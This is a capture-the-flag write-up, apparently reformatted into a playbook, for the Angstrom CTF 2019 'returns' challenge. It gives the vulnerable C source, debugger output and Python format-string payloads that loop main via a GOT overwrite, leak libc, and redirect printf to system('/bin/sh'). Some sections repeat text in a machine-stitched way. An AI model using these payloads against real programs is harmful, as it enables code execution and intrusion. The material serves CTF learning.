# Angstrom CTF 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3903209AFA3B0CDE`
> Repository: justcatthefish/ctf-writeups
> Original path: 2019-04-25-Angstrom2019/pwn/returns/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/returns/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2019 04 25 Angstrom 2019
**Difficulty:** 

## Description

Need to make a return? This program might be able to help you out (source, libc). /problems/2019/returns/ nc shell.actf.co 19307 Author: kmh11

## Concept

Need to make a return? This program might be able to help you out (source, libc). /problems/2019/returns/ nc shell.actf.co 19307 Author: kmh11

## Objective

Reproduce the documented solution for Angstrom CTF 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Given source code
- Custom loop
- GOT when calling first vulnerable printf for the first time
- GOT when calling first vulnerable printf for the first time (command 2)

## Tools

netcat, python, gdb, checksec

## Phases

### exploitation: Given source code

We are given the task's binary, the libc (which happens to be the libc from Ubuntu 16.04 Xenial) and... the source code! This task is almost identical to the angstrom's purchases task except it doesn't have the flag function which gave us the flag. Knowing that, we already know the vulnerability - format-string vulnerability. The plan is to call system("/bin/sh"), so we need the libc base address. Then, knowing system address we want to redirect execution to it and pass "/bin/sh" as an argument.

```c
#include 
#include 
#include 

int main() {
	gid_t gid = getegid();
	setresgid(gid, gid, gid);
	setvbuf(stdin, NULL, _IONBF, 0);
	setvbuf(stdout, NULL, _IONBF, 0);

	char item[50];
	printf("What item would you like to return? ");
	fgets(item, 50, stdin);
	item[strlen(item)-1] = 0;

	if (strcmp(item, "nothing") == 0) {
		printf("Then why did you even come here? ");
	} else {
		printf("We didn't sell you a ");
		printf(item);
		printf(". You're trying to scam us! We don't even sell ");
		printf(item);
		printf("s. Leave this place and take your ");
		printf(item);
		printf(" with you. ");
	}
	printf("Get out!\n");
	return 0;
}
```

### analysis: Custom loop

From 0x401303 jumping to 0x40122e. We need only to overwrite last 2 Bytes of the address, because puts got entry already contains similar address.

Documented artifact:
0x40122e     mov    rdx, qword ptr [rip + 0x2e4b] 
0x401235     lea    rax, [rbp - 0x40]
0x401239     mov    esi, 0x32
0x40123e     mov    rdi, rax
0x401241     call   fgets@plt   # fgets(item, 50, stdin);
(...)
0x4012fc     lea    rdi, [rip + 0xdcc]
0x401303     call   puts@plt

### analysis: GOT when calling first vulnerable printf for the first time

The binary also overwrites byte before first nullbyte with a nullbyte. Thus we insert dummy a right before padding of nullbytes.

Documented artifact:
0x401296     lea    rax, [rbp - 0x40]
   0x40129a     mov    rdi, rax
   0x40129d     mov    eax, 0
 ► 0x4012a2     call   printf@plt

### analysis: GOT when calling first vulnerable printf for the first time (command 2)

The binary also overwrites byte before first nullbyte with a nullbyte. Thus we insert dummy a right before padding of nullbytes.

```bash
pwndbg> got
GOT protection: Partial RELRO | GOT functions: 9
[0x404018] puts@GLIBC_2.2.5 -> 0x401036 (puts@plt+6) ◂— push   0 /* 'h' */
(...)
```

### analysis: Payload creating a loop:

Perform the documented Payload creating a loop: step.

```python
got_puts = 0x404018
before_fgets = 0x40122e

payload = "%018u%12$hhn%028u%13$hhn" # set 40122e
payload += 'a'
payload += '\x00' * (32-len(payload))
payload += p64(got_puts+1)
payload += p64(got_puts)
payload += '\n'
```

### analysis: How to get a libc leak then?

Luckily there is libc_start_main+240 address on the stack when calling vulnerable printf.

Documented artifact:
0x401296     lea    rax, [rbp - 0x40]
   0x40129a     mov    rdi, rax
   0x40129d     mov    eax, 0
 ► 0x4012a2     call   printf@plt 
        format: 0x7fffffffe5f0 ◂— 0x3200007024383125 /* '%18$p' */
        vararg: 0x7fffffffbf48 ◂— "We didn't sell you a 507360000000000000000004158470016 "

pwndbg> stack 20
00:0000│ rsp  0x7fffffffe5d8 —▸ 0x401308 (main+354) ◂— mov    eax, 0
01:0008│      0x7fffffffe5e0 —▸ 0x7ffff7ffe168 ◂— 0x0
02:0010│      0x7fffffffe5e8 ◂— 0xf0b5ff
03:0018│ rdi  0x7fffffffe5f0 ◂— 0x3200007024383125 /* '%18$p' */
04:0020│      0x7fffffffe5f8 ◂— '$hhn%028u%13$hhn'
05:0028│      0x7fffffffe600 ◂— 'u%13$hhn'
06:0030│      0x7fffffffe608 ◂— 0x0
07:0038│      0x7fffffffe610 —▸ 0x404019 (_GLOBAL_OFFSET_TABLE_+25) ◂— 0x2000000000004012
08:0040│      0x7fffffffe618 —▸ 0x404018 (_GLOBAL_OFFSET_TABLE_+24) —▸ 0x40122e (main+136) ◂— mov    rdx, qword ptr [rip + 0x2e4b]
09:0048│      0x7fffffffe620 —▸ 0x7fffffff000a ◂— 0x0
0a:0050│      0x7fffffffe628 ◂— 0xb264bae28067b100
0b:0058│ rbp  0x7fffffffe630 —▸ 0x401330 (__libc_csu_init) ◂— endbr64 
0c:0060│      0x7fffffffe638 —▸ 0x7ffff7a2d830 (__libc_start_main+240) ◂— mov    e

### analysis: Payload leaking libc address:

With the libc leak, we calculate libc base address and then the address of a system function. Now, how do we call it with "/bin/sh"? We'll abuse another vulnerable printf call. With one of the printfs we overwrite got entry of printf with system, and using another one we call system("/bin/sh"). We need to pass "/bin/sh" and rest of the payload at the same time. Luckily one can safely spawn shell with system("/bin/sh;[rest of payload]"). Most of the times we'll need to overwrite only last 3 bytes

```python
payload2 = "%18$p"
payload2 += '\n'

io.send(payload2)
io.recvuntil('sell you a ')
libc_leak_hex_str = io.recvuntil('.') # (__libc_start_main+240) 
print(libc_leak_hex_str[:-1])
libc_start_main_addr_240 = int(libc_leak_hex_str[2:-1], 16)

libc_start_main_addr = libc_start_main_addr_240 - 240
libc_start_main_offset = 0x20740
libc_base_addr = libc_start_main_addr - libc_start_main_offset
libc_system_offset = 0x45390
libc_system_addr = libc_base_addr + libc_system_offset
```

**Expected:** [0x404038] printf@GLIBC_2.2.5 -> 0x7ffff7a62800 (printf) ◂— sub    rsp, 0xd8
{} 0x7ffff7a52390

### analysis: Payload leaking libc address: (command 2)

With the libc leak, we calculate libc base address and then the address of a system function. Now, how do we call it with "/bin/sh"? We'll abuse another vulnerable printf call. With one of the printfs we overwrite got entry of printf with system, and using another one we call system("/bin/sh"). We need to pass "/bin/sh" and rest of the payload at the same time. Luckily one can safely spawn shell with system("/bin/sh;[rest of payload]"). Most of the times we'll need to overwrite only last 3 bytes

```c
unsigned int d = 13378;
printf("aha%02147483614u!", d);    // prints "aha[zeroes]!"
printf("aha%02147483615u!", d);    // prints "aha"
```

**Expected:** [0x404038] printf@GLIBC_2.2.5 -> 0x7ffff7a62800 (printf) ◂— sub    rsp, 0xd8
{} 0x7ffff7a52390

### exploitation: Payload spawning shell:

When we overwrite 4 bytes at the same time, the binary prints massive amount of zeroes. Printing them to the console takes ages... but finally spawns our beloved shell. @mzr - justCatTheFish

```python
got_printf = 0x404038

payload = "/bin/sh;"

# lowest 4B
to_write = libc_system_addr & 0xffffffff
to_write -= len("/bin/sh;")

payload += "%0{}u%14$n".format(to_write)
payload += 'a' # overwritten with NULLBYTE by binary itself
payload += '\x00' * ((8 - len(payload)) % 8)
# aligned to 8B
assert(payload[-1] == '\x00') # at least one NULLBYTE required

payload += p64(got_printf)
payload += '\n'

assert(len(payload) <= 50)
io.send(payload)
```

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2019-04-25-Angstrom2019/pwn/returns/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2019-04-25-Angstrom2019/pwn/returns/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
